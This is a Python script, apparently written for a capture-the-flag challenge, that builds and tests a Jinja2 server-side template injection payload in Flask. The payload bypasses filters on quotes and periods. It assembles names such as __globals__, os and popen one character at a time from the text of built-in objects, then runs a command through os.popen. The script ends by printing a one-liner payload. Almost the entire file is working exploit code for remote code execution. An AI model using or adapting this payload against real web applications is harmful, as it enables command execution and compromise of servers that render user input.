#!/usr/bin/env python3
"""Complete SSTI payload using request.args for 'b'"""
from flask import Flask, render_template_string, request

app = Flask(__name__)

# Character map from lipsum|string = "<function generate_lorem_ipsum at 0x...>"
# 0:<, 1:f, 2:u, 3:n, 4:c, 5:t, 6:i, 7:o, 8:n, 9: , 10:g, 11:e, 12:n, 13:e
# 14:r, 15:a, 16:t, 17:e, 18:_, 19:l, 20:o, 21:r, 22:e, 23:m, 24:_
# 25:i, 26:p, 27:s, 28:u, 29:m

# dict|string = "<class 'dict'>" → d at index 8

@app.route('/home')
def home():
    # This is the SSTI payload that:
    # 1. Extracts 'b' from request.args (we visit /home?b=1)
    # 2. Builds __globals__, __getitem__, etc.
    # 3. Gets '/' from os.__file__[0]
    # 4. Runs /readflag

    # First, let's test building strings and extracting 'b'
    test1 = """
{%set p=lipsum|string%}
{%set d=dict|string%}
{%set u=p[18]%}

{# Build 'args' = a r g s #}
{%set ar=p[15]~p[14]~p[10]~p[27]%}

{# Build 'items' = i t e m s #}
{%set it=p[6]~p[5]~p[11]~p[23]~p[27]%}

args_str={{ar}}, items_str={{it}}

{# Now get request.args.items() and extract 'b' #}
{%set ra=request|attr(ar)%}
request.args={{ra}}

{%set rit=ra|attr(it)()%}
items={{rit|list}}

{# Get first item, first element (the key 'b') #}
{%set b=(rit|list|first)[0]%}
b={{b}}
"""
    result1 = render_template_string(test1)
    print("Test 1 - Extract 'b' from request.args:")
    print(result1)

    # Now build the full payload
    full_payload = """
{%set p=lipsum|string%}
{%set d=dict|string%}
{%set u=p[18]%}

{# Build helper strings #}
{%set ar=p[15]~p[14]~p[10]~p[27]%}
{%set it=p[6]~p[5]~p[11]~p[23]~p[27]%}

{# Extract 'b' from request.args (requires ?b=1 in URL) #}
{%set b=((request|attr(ar)|attr(it)()|list|first)[0])%}

{# Build __globals__ = _ _ g l o b a l s _ _ #}
{%set gl=u~u~p[10]~p[19]~p[7]~b~p[15]~p[19]~p[27]~u~u%}

{# Build __getitem__ = _ _ g e t i t e m _ _ #}
{%set gi=u~u~p[10]~p[11]~p[5]~p[6]~p[5]~p[11]~p[23]~u~u%}

{# Build 'os' #}
{%set os=p[7]~p[27]%}

{# Build __file__ = _ _ f i l e _ _ #}
{%set fi=u~u~p[1]~p[6]~p[19]~p[11]~u~u%}

{# Build 'popen' = p o p e n #}
{%set po=p[26]~p[7]~p[26]~p[11]~p[3]%}

{# Build 'read' = r e a d #}
{%set re=p[14]~p[11]~p[15]~d[8]%}

{# Build 'readflag' = r e a d f l a g #}
{%set rf=p[14]~p[11]~p[15]~d[8]~p[1]~p[19]~p[15]~p[10]%}

{# Debug output #}
gl={{gl}}
gi={{gi}}
os={{os}}
fi={{fi}}
po={{po}}
re={{re}}
rf={{rf}}

{# Get os module #}
{%set osmod=lipsum|attr(gl)|attr(gi)(os)%}
os_module={{osmod}}

{# Get '/' from os.__file__[0] #}
{%set sl=(osmod|attr(fi))[0]%}
slash={{sl}}

{# Build command: /readflag #}
{%set cmd=sl~rf%}
cmd={{cmd}}

{# Execute! #}
{{lipsum|attr(gl)|attr(gi)(os)|attr(po)(cmd)|attr(re)()}}
"""

    result2 = render_template_string(full_payload)
    print("\nTest 2 - Full payload debug:")
    print(result2)

    return "Done"

# Test with request context
print("Testing with /home?b=1")
with app.test_request_context('/home?b=1'):
    home()

# Now create the actual one-liner payload
print("\n" + "="*50)
print("FINAL PAYLOAD (one-liner):")
print("="*50)

final_payload = """{%set p=lipsum|string%}{%set d=dict|string%}{%set u=p[18]%}{%set ar=p[15]~p[14]~p[10]~p[27]%}{%set it=p[6]~p[5]~p[11]~p[23]~p[27]%}{%set b=((request|attr(ar)|attr(it)()|list|first)[0])%}{%set gl=u~u~p[10]~p[19]~p[7]~b~p[15]~p[19]~p[27]~u~u%}{%set gi=u~u~p[10]~p[11]~p[5]~p[6]~p[5]~p[11]~p[23]~u~u%}{%set os=p[7]~p[27]%}{%set fi=u~u~p[1]~p[6]~p[19]~p[11]~u~u%}{%set po=p[26]~p[7]~p[26]~p[11]~p[3]%}{%set re=p[14]~p[11]~p[15]~d[8]%}{%set rf=p[14]~p[11]~p[15]~d[8]~p[1]~p[19]~p[15]~p[10]%}{%set sl=(lipsum|attr(gl)|attr(gi)(os)|attr(fi))[0]%}{%set cmd=sl~rf%}{{lipsum|attr(gl)|attr(gi)(os)|attr(po)(cmd)|attr(re)()}}"""

print(final_payload)
print(f"\nLength: {len(final_payload)}")
print(f"Contains quote: {'\"' in final_payload or chr(39) in final_payload}")
print(f"Contains period: {'.' in final_payload}")

# Test the final payload
print("\n" + "="*50)
print("Testing final payload:")
print("="*50)

with app.test_request_context('/home?b=1'):
    try:
        result = render_template_string(final_payload)
        print(f"Result: {result}")
    except Exception as e:
        print(f"Error: {e}")
        import traceback
        traceback.print_exc()
